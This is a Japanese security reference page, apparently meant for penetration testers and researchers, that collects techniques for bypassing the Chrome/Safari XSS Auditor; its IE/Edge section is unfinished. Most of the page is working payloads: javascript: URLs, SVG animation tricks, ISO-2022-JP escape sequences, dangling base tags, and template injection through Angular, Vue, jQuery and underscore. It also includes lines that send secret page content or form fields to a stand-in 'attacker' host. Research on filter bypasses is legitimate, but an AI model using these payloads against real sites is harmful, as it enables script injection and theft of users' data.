XSS Auditor、XSSフィルターのバイパスについてまとめたページです。Chrome/Safari、IE11/Edgeの最新版で動くものが掲載対象です。
あなたが脆弱性を診断する立場の人なら、攻撃可能であることを説得力を持って証明するために、あなたがセキュリティ研究者なら、更なるバイパスの発見にお役立てください。
掲載しているのは、一般的な状況でバイパスできるものです。ここに方法が載っていなくても、実際の場面で悪用できないと決まった訳ではありません。バイパスできるかどうかにかかわらず、必ず根本的なXSS対策を行うことをお勧めします。

# 目次
- [XSS Auditor](#xss-auditor)
  - [遮断対象でないもの](#遮断対象でないもの)
    - [文字列リテラルで起こるXSS](#文字列リテラルで起こるxss)
    - [URL単独で成立するXSS(入力値が直接aタグのhref部分に入る場合など)](#url単独で成立するxss入力値が直接aタグのhref部分に入る場合など)
    - [2つ以上の注入ポイントがある場合](#2つ以上の注入ポイントがある場合)
    - [文字列の操作がある場合](#文字列の操作がある場合)
      - [削除される場合](#削除される場合)
      - [置換される場合](#置換される場合)
    - [リクエスト文字列をdocument.write()するもの以外のDOM based XSS](#リクエスト文字列をdocumentwriteするもの以外のdom-based-xss)
    - [http(s):リンクの作成](#httpsリンクの作成)
    - [外部にリクエストを送信できるタグ](#外部にリクエストを送信できるタグ)
    - [任意のCSSの記述](#任意のcssの記述)
  - [バイパス](#バイパス)
    - [&lt;object&gt;と&lt;param name=url/code&gt;の利用(Chromeのみ)](#objectとparam-nameurlcodeの利用chromeのみ)
    - [SVGアニメーションのvalues属性の利用](#svgアニメーションのvalues属性の利用)
    - [半端なbaseタグの利用(Safariのみ)](#半端なbaseタグの利用safariのみ)
      - [Flashの利用](#flashの利用)
      - [相対URLでロードしているスクリプトの利用](#相対urlでロードしているスクリプトの利用)
    - [ISO-2022-JPのエスケープシーケンスの利用](#iso-2022-jpのエスケープシーケンスの利用)
    - [リンクと半端なbaseタグの利用](#リンクと半端なbaseタグの利用)
    - [同一ドメインのリソースの利用](#同一ドメインのリソースの利用)
      - [パスにXSSがあるケース(Chromeのみ)](#パスにxssがあるケースchromeのみ)
      - [ファイルのアップロード機能](#ファイルのアップロード機能)
      - [Flashとflashvarsの利用](#flashとflashvarsの利用)
      - [FlashのExternalInterface.objectIDとExternalInterface.call()の利用](#flashのexternalinterfaceobjectidとexternalinterfacecallの利用)
      - [Angularの利用](#angularの利用)
      - [Vue.jsの利用](#vuejsの利用)
      - [jQueryの利用](#jqueryの利用)
      - [underscore.jsの利用](#underscorejsの利用)
      - [JSXTransformer/babel-standaloneなどのJSX変換スクリプトの利用](#jsxtransformerbabel-standaloneなどのjsx変換スクリプトの利用)
    - [半端なformタグの利用(情報の取得のみ)](#半端なformタグの利用情報の取得のみ)
  - [過去のバイパス](#過去のバイパス)
- [IE/EdgeのXSSフィルター](#ieedgeのxssフィルター)
  - [遮断対象でないもの](#遮断対象でないもの-1)
  - [バイパス](#バイパス-1)
  - [過去のバイパス](#過去のバイパス-1)
# XSS Auditor
## 遮断対象でないもの
初めから保護が提供されていない文脈では、特別な細工なしにスクリプトを実行できる。
### 文字列リテラルで起こるXSS
https://vulnerabledoma.in/bypass/str_literal?q=%22%3Balert(1)//
```html
<script>var q="";alert(1)//"</script>
```
### URL単独で成立するXSS(入力値が直接aタグのhref部分に入る場合など)
https://vulnerabledoma.in/bypass/link?q=javascript:alert(1)
```html
<a href="javascript:alert(1)">Link</a>
```
### 2つ以上の注入ポイントがある場合
(2つ以上で起こるかなりのケースを遮断できているようにみえるが、過去に報告されたケース( [#96616](https://bugs.chromium.org/p/chromium/issues/detail?id=96616) [#403636](https://bugs.chromium.org/p/chromium/issues/detail?id=403636) )でWontFixになっていることから、遮断対象でない方に分類。)

https://vulnerabledoma.in/bypass/text?type=2&q=%60-alert(1)%3C/script%3E%3Cscript%3E%60
```html
<div>`-alert(1)</script><script>`</div>
<div>`-alert(1)</script><script>`</div>
```
### 文字列の操作がある場合
一部の文字列が削除されたり置換されるとき、その文字列を間に置くと遮断できない。

#### 削除される場合
https://vulnerabledoma.in/bypass/text?type=6&q=%3Csvg%20o%3Cscript%3Enload=alert(1)%3E
```html
<svg o<script>nload=alert(1)>
↓
<svg onload=alert(1)>
```
#### 置換される場合
https://vulnerabledoma.in/bypass/text?type=7&q=%3Cscript%3E/%26/-alert(1)%3C/script%3E
```html
<script>/&/-alert(1)</script>
↓
<script>/&amp;/-alert(1)</script>
```
### リクエスト文字列を`document.write()`するもの以外のDOM based XSS
https://vulnerabledoma.in/bypass/dom_innerhtml#%3Cimg%20src=x%20onerror=alert(1)%3E
```html
<body>
<script>
hash=location.hash.slice(1);
document.body.innerHTML=decodeURIComponent(hash);
</script>
</body>
```
https://vulnerabledoma.in/bypass/dom_redirect#javascript:alert(1)
```html
<script>
location.href=decodeURIComponent(location.hash.slice(1));
</script>
```

これ以下はスクリプトの実行には至らないが、記述が許容されており、ある程度攻撃に利用できる可能性を持つもの。

### http(s):リンクの作成
https://vulnerabledoma.in/bypass/text?q=%3Ca%20href=https://attacker/%3ESession%20expired.%20Please%20login%20again.%3C/a%3E
```html
<a href=https://attacker/>Session expired. Please login again.</a>
```
### 外部にリクエストを送信できるタグ
片方を閉じない引用符を使うなどして、画像などのリクエストに秘密情報を含むことができる場合がある。

https://vulnerabledoma.in/bypass/text?type=8&q=%3Cimg%20src=%22https://attacker/?data=
```html
<p><img src="https://attacker/?data=</p>
<p>This is a secret text.</p>
<p id="x">AAA</p>
```
### 任意のCSSの記述
ページの見た目を偽装することだけでなく、同じページに機密情報を含んでいる場合、CSSのみを使って情報を取得できる可能性がある。詳しくはURLを参照。

参考URL:
* http://www.businessinfo.co.uk/labs/talk/The_Sexy_Assassin.ppt
* http://masatokinugawa.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html

http://vulnerabledoma.in/bypass/text?q=%3Cstyle%3E@import%20%27//attacker/test.css%27%3C/style%3E
```html
<style>@import '//attacker/test.css'</style>
```
https://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=stylesheet%20href=//attacker/test.css%3E
```html
<link rel=stylesheet href=//attacker/test.css>
```
## バイパス

### `<object>`と`<param name=url/code>`の利用(Chromeのみ)
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. ターゲットの環境でFlashが利用できる

参考URL:
* http://masatokinugawa.l0.cm/2016/12/xss12.html

PoC:

https://vulnerabledoma.in/bypass/text?q=%3Cobject%20allowscriptaccess=always%3E%3Cparam%20name=url%20value=https://l0.cm/xss.swf%3E
```html
<object allowscriptaccess=always><param name=url value=https://l0.cm/xss.swf>
```
https://vulnerabledoma.in/bypass/text?q=%3Cobject%20allowscriptaccess=always%3E%3Cparam%20name=code%20value=https://l0.cm/xss.swf%3E
```html
<object allowscriptaccess=always><param name=code value=https://l0.cm/xss.swf>
```

### SVGアニメーションのvalues属性の利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=709365

PoC(Chrome):

https://vulnerabledoma.in/bypass/text?q=%3Csvg%3E%3Canimate%20href=%23x%20attributeName=href%20values=%26%23x3000%3Bjavascript:alert(1)%20/%3E%3Ca%20id=x%3E%3Crect%20width=100%20height=100%20/%3E%3C/a%3E
```html
<svg><animate href=#x attributeName=href values=&#x3000;javascript:alert(1) /><a id=x><rect width=100 height=100 /></a>
```

PoC(Safari):

https://vulnerabledoma.in/char_test?body=%3Csvg%20xmlns:xlink=http://www.w3.org/1999/xlink%3E%3Canimate%20xlink:href=%23x%20attributeName=%22xlink:href%22%20values=%22%26%23x3000%3Bjavascript:alert(1)%22%20/%3E%3Ca%20id=x%3E%3Crect%20width=100%20height=100%20/%3E%3C/a%3E
```html
<svg xmlns:xlink=http://www.w3.org/1999/xlink><animate xlink:href=#x attributeName="xlink:href" values="&#x3000;javascript:alert(1)" /><a id=x><rect width=100 height=100 /></a>
```

### 半端なbaseタグの利用(Safariのみ)

#### Flashの利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. 直後に空白文字がこないか、それ以降に`'"`がある
3. ターゲットの環境でFlashが利用できる

参考URL:
* http://masatokinugawa.l0.cm/2016/05/xss8.html

PoC:

(直後に空白文字がない場合) https://vulnerabledoma.in/bypass/text?type=3&q=%3Cembed%20allowscriptaccess=always%20src=/xss.swf%3E%3Cbase%20href=//l0.cm/
```html
<div><embed allowscriptaccess=always src=/xss.swf><base href=//l0.cm/</div>
```
(直後に空白文字がある場合) https://vulnerabledoma.in/bypass/text?type=4&q=%3Cembed%20allowscriptaccess=always%20src=/xss.swf%3E%3Cbase%20href=%22//l0.cm/
```html
<div> <embed allowscriptaccess=always src=/xss.swf><base href="//l0.cm/ </div><div id="x"></div>
```

#### 相対URLでロードしているスクリプトの利用
1. 任意のタグが書けるXSSがある
2. 直後に空白文字がこないか、それ以降に`'"`がある
3. それ以降に相対URLでスクリプトをロードしている部分がある

PoC:

https://vulnerabledoma.in/bypass/text?type=9&q=%3Cbase%20href=//cors.l0.cm/
```html
<div><base href=//cors.l0.cm/</div>
<script src=/test.js></script>
```

### ISO-2022-JPのエスケープシーケンスの利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. ページに文字コード指定がない

補足:

ISO-2022-JPのHTML中において、`[0x1B](B`、`[0x1B](H`、`[0x1B](J`というバイト列は無視される。これを反応文字列の間に挟むことでバイパスできる。また、Chrome/Safariでは、`[0x1B]$@[0x0A]`といったバイト列は`[0x0A]`と同じ扱いとなるが、XSS Auditorはうまく解釈できずバイパスが起きる。

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=114941
* https://l0.cm/encodings/test3/

PoC:
* http://vulnerabledoma.in/bypass/text?q=%3Cmeta%20charset=iso-2022-jp%3E%3Csvg%20o%1B(Bnload=alert(1)%3E
* http://vulnerabledoma.in/bypass/text?q=%3Cmeta%20charset=iso-2022-jp%3E%3Csvg%20o%1B(Hnload=alert(1)%3E
* http://vulnerabledoma.in/bypass/text?q=%3Cmeta%20charset=iso-2022-jp%3E%3Csvg%20o%1B(Jnload=alert(1)%3E
```html
<meta charset=iso-2022-jp><svg o[0x1B](Bnload=alert(1)>
```
(※$記号が勝手にエンコードされて意図したとおりに動かないため、$を含む手法でリダイレクトを挟んでいます)
* [https://vulnerabledoma.in/char_test?body=%3Cmeta%20charset=iso-2022-jp%3E%3Cscript%3Ealert(1)%1B$@%0A%3C/script%3E](https://tinyurl.com/lugwbrm)
* [https://vulnerabledoma.in/char_test?body=%3Cmeta%20charset=iso-2022-jp%3E%3Cscript%3Ealert(1)%1B$B%0A%3C/script%3E](https://tinyurl.com/lc5l8az)
* https://vulnerabledoma.in/char_test?body=%3Cmeta%20charset=iso-2022-jp%3E%3Cscript%3Ealert(1)%1B(I%0A%3C/script%3E
* [https://vulnerabledoma.in/char_test?body=%3Cmeta%20charset=iso-2022-jp%3E%3Cscript%3Ealert(1)%1B$@%0D%3C/script%3E](https://tinyurl.com/kveysyx)
```html
<meta charset=iso-2022-jp><script>alert(1)[0x1B]$@[0x0A]</script>
```

### リンクと半端なbaseタグの利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. 直後に空白文字がある
3. それ以降に`'"`がある

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=719962

PoC:

https://vulnerabledoma.in/bypass/text?type=4&q=%3Ca%20href=/**/alert(1)%3EXSS%3C/a%3E%3Cbase%20href=%22javascript:\
```html
<div> <a href=/**/alert(1)>XSS</a><base href="javascript:\ </div><div id="x"></div>
```
### 同一ドメインのリソースの利用
XSS Auditorはクエリを持たない同一ドメインのリソースのロードを遮断しない。同一ドメインに攻撃に必要なリソースを配置できた場合、いくつかのケースでバイパスが可能になる。

#### パスにXSSがあるケース(Chromeのみ)
攻撃可能条件: 
1. 任意のタグが書けるXSSがパスにある
2. そのページの表示にクエリを必要としない

PoC:

https://vulnerabledoma.in/bypass/path/%3Clink%20rel=import%20href=%22%2Fbypass%2Fpath%2F%3Cscript%3Ealert(1)%3C%2Fscript%3E%22%3E
```html
PATH_INFO:/<link rel=import href="/bypass/path/<script>alert(1)</script>">
```
#### ファイルのアップロード機能
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジンにユーザーがアップロードしたファイルをホストしている

PoC:

https://vulnerabledoma.in/bypass/text?q=%3Cscript%20src=/bypass/usercontent/xss.js%3E%3C/script%3E
```html
<script src=/bypass/usercontent/xss.js></script>
```
(Chromeのみ)
https://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=import%20href=/bypass/usercontent/icon.jpg%3E
```html
<link rel=import href=/bypass/usercontent/icon.jpg>
```
#### Flashと`flashvars`の利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジンに`ExnternalInterface.call()`にパラメータ文字列を未エスケープで渡しているFlashがある
3. ターゲットの環境でFlashが利用できる

補足:

`flashvars`属性を使えば、直接クエリにFlashのパラメータを与えなくても、パラメータ渡しできる。(= Flash側で、直接Flashを開くことによるXSSの対策としてURLからのパラメータ渡しが制限されている場合でも`flashvars`で渡すことができる。) なお、`Content-Security-Policy: default-src 'self'`のようなCSPがある時などに、CSPのバイパスにも利用できる。

PoC:

https://vulnerabledoma.in/bypass/text?csp=self&q=%3Cembed%20name=a%20flashvars=%27autoplay=true%26file=%22})\%22)-(alert=alert(1)))}catch(e){}//%27%20allowscriptaccess=always%20src=//vulnerabledoma.in/bypass/wp-includes/js/mediaelement/flashmediaelement.swf%3E
```html
<embed name=a flashvars='autoplay=true&file="})\")-(alert=alert(1)))}catch(e){}//' allowscriptaccess=always src=//vulnerabledoma.in/bypass/wp-includes/js/mediaelement/flashmediaelement.swf>
```
ActionScript:
```as
ExternalInterface.call("setTimeout", ExternalInterface.objectID + '_event' + "('" + eventName + "'," + eventValues + ")", 0);
```
#### Flashの`ExternalInterface.objectID`と`ExternalInterface.call()`の利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジンに`ExternalInterface.objectID`が`ExternalInterface.call()`に渡されているFlashがある
3. ターゲットの環境でFlashが利用できる

補足:

`ExternalInterface.objectID`は埋め込みに利用されたタグのname属性の値が設定されるプロパティであり、単独ではXSSできないが、バイパスに限っては利用できる。なお、`Content-Security-Policy: default-src 'self'`のようなCSPの制限がある時などに、CSPのバイパスにも利用できる。

PoC:

https://vulnerabledoma.in/bypass/text?csp=self&q=%3Cembed%20name=%27alert(1)-%27%20allowscriptaccess=always%20src=//vulnerabledoma.in/bypass/wp-includes/js/mediaelement/flashmediaelement.swf%3E
```html
<embed name='alert(1)-' allowscriptaccess=always src=//vulnerabledoma.in/bypass/wp-includes/js/mediaelement/flashmediaelement.swf>
```
ActionScript:
```as
ExternalInterface.call(ExternalInterface.objectID + '_init');
```
#### Angularの利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジン上に、Angularをホストしているか、CORSに対応したCDNからAngularをロードしているページがある

補足:

Angularはng-appという属性を持つタグ内で{{}}で囲まれたテンプレートを展開しようとする。テンプレートはスクリプトを実行できる。

参考URL:
* http://blog.portswigger.net/2016/01/xss-without-html-client-side-template.html

PoC:

https://vulnerabledoma.in/bypass/text?q=%3Cscript%20src=%22/js/angular1.6.4.min.js%22%3E%3C/script%3E%3Cp%20ng-app%3E{{constructor.constructor(%27alert(1)%27)()}}
```html
<script src="/js/angular1.6.4.min.js"></script><p ng-app>{{constructor.constructor('alert(1)')()}}
```

同じオリジン上に、CORSに対応したCDNからAngularをロードしているページがあれば、HTML Importsから間接的にロードすることで外部オリジンのリソースでもロードできる。

(Chromeのみ) https://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=import%20href=angular.html%3E%3Cp%20ng-app%3E{{constructor.constructor(%27alert(1)%27)()}}
```html
<link rel=import href=angular.html><p ng-app>{{constructor.constructor('alert(1)')()}}
```
#### Vue.jsの利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジン上に、Vue.jsをホストしているか、CORSに対応したCDNからロードしているページがある
3. 細工したタグに対してテンプレートの展開を実行できるスクリプトがそのページまたは同じオリジン上に存在する

PoC:

(この例はChromeのみ) http://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=import%20href=/bypass/vue.html%3E%3Cdiv%20id=app%3E{{constructor.constructor(%27alert(1)%27)()}}
```html
<link rel=import href=/bypass/vue.html><div id=app>{{constructor.constructor('alert(1)')()}}
```
#### jQueryの利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジン上に、jQueryをホストしているか、CORSに対応したCDNからjQueryをロードしているページがある
3. 細工したformタグに対してjQueryの追加系関数を実行できるスクリプトがそのページまたは同じオリジン上に存在する

補足:

jQueryの追加系関数とは、`after`,`before`,`prepend`,`append`,`html`,`replaceWith`,`wrap`,`wrapAll`,`insertBefore`,`insertAfter`,`prependTo`,`appendTo`などのこと。`ownerDocument`というname属性を持ったフォーム部品を使うことで、[Node.ownerDocument](https://developer.mozilla.org/ja/docs/Web/API/Node/ownerDocument)の参照先を誤解させ、本来スクリプトを実行させない場面で実行してしまう(このような手法は[DOM Clobbering](https://www.slideshare.net/x00mario/in-the-dom-no-one-will-hear-you-scream/21)という名で知られる)。さらに、実行前にスクリプトブロックの`<!--`を[削除する処理がある](https://github.com/jquery/jquery/blob/a6b0705294d336ae2f63f7276de0da1195495363/src/manipulation.js#L206)ことと、Auditorはコメントしか含まないスクリプトブロックを遮断しないことが組み合わさってバイパスが起こっている。

参考URL:
* https://sirdarckcat.github.io/csp/jquery.html

PoC:

https://vulnerabledoma.in/bypass/text?type=5&q=%3Cform%20class=child%3E%3Cinput%20name=ownerDocument%3E%3Cscript%3E%3C!--alert(1)%3C/script%3E%3C/form%3E
```html
<!DOCTYPE html>
<html>
<head>
<script src="/js/jquery-3.2.1.min.js"></script>
<script>
$(document).ready(function(){
    // code taken from http://api.jquery.com/after/
    $( ".container" ).after( $( ".child" ) );
});
</script>
</head>
<body>
<!-- XSS -->
<form class=child><input name=ownerDocument><script><!--alert(1)</script></form>
<!-- XSS -->
<p class="container"></p>
</body>
<!-- Inspired by @sirdarckcat CSP bypass trick: https://sirdarckcat.github.io/csp/jquery.html -->
</html>
```
(この例はChromeのみ) https://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=import%20href=/bypass/jquery.html%3E%3Cp%20class=container%3E%3C/p%3E%3Cform%20class=child%3E%3Cinput%20name=ownerDocument%3E%3Cscript%3E%3C!--alert(1)%3C/script%3E%3C/form%3E
```html
<link rel=import href=/bypass/jquery.html><p class=container></p><form class=child><input name=ownerDocument><script><!--alert(1)</script></form>
```
#### underscore.jsの利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. 同じオリジン上に、underscore.jsをホストしているか、CORSに対応したCDNからロードしているページがある
3. 細工したscriptタグに対してテンプレートの展開を実行できるスクリプトがそのページまたは同じオリジン上に存在する

PoC:

(この例はChromeのみ) https://vulnerabledoma.in/bypass/text?q=%3Clink%20rel=import%20href=/bypass/underscore.html%3E%3Cscript%20id=template%3E//%3C%alert`1`%%3E%3C/script%3E
```html
<link rel=import href=/bypass/underscore.html><script id=template>//<%alert`1`%></script>
```
#### JSXTransformer/babel-standaloneなどのJSX変換スクリプトの利用
攻撃可能条件: 
1. 任意のタグが書けるXSSがある
2. 同じオリジン上に、JSXTransformer.jsなどのJSX変換スクリプトをホストしているか、CORSに対応したCDNからそれらをロードしているページがある

補足:

変換スクリプトがSVGのスクリプトブロックをHTMLのスクリプトブロックと同じようにパースしていることを利用。本来は実行されない`<!--`から`-->`に囲まれたコメント部分がスクリプトとして評価される。

PoC:

(この例はChromeのみ) https://vulnerabledoma.in/bypass/text?charset=utf-8&type=1&q=%3Clink%20rel=import%20href=/bypass/babel-standalone.html%3E%3Csvg%3E%3Cscript%20type=%22text/jsx%22%3E//%3C!--%0aalert(1)//--%3E%3C/svg%3E%3Cscript%3E0%3C/script%3E
```html
<link rel=import href=/bypass/babel-standalone.html><svg><script type=text/jsx>//<!--
alert(1)//--></svg><script>0</script>
```
### 半端なformタグの利用(情報の取得のみ)
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. 秘密情報を含む既存のフォーム内容の送信先になれる位置に新たなformタグを置ける

参考URL:
* https://bugs.chromium.org/p/chromium/issues/detail?id=719092

PoC:

(フォーム内にいる場合) https://vulnerabledoma.in/bypass/form?q=%22%3E%3C/form%3E%3Cform%20action=https://attacker/
```html
<form action="form">
<input type="hidden" name="q" value=""></form><form action=https://attacker/">
<input type="hidden" name="q2" value="">
<input type="hidden" name="secret" value="a09d3ef0">
<input type="submit">
</form>
```
(フォーム外にいる場合) https://vulnerabledoma.in/bypass/form2?q=%3Cbutton%20form=f%3ECLICK%3Cform%20id=f%20action=https://attacker/
```html
<div><button form=f>CLICK<form id=f action=https://attacker/</div>
<form action="form2">
<input type="hidden" name="secret" value="a09d3ef0">
</form>
```
## 過去のバイパス
WIP

# IE/EdgeのXSSフィルター
WIP
## 遮断対象でないもの
## バイパス
## 過去のバイパス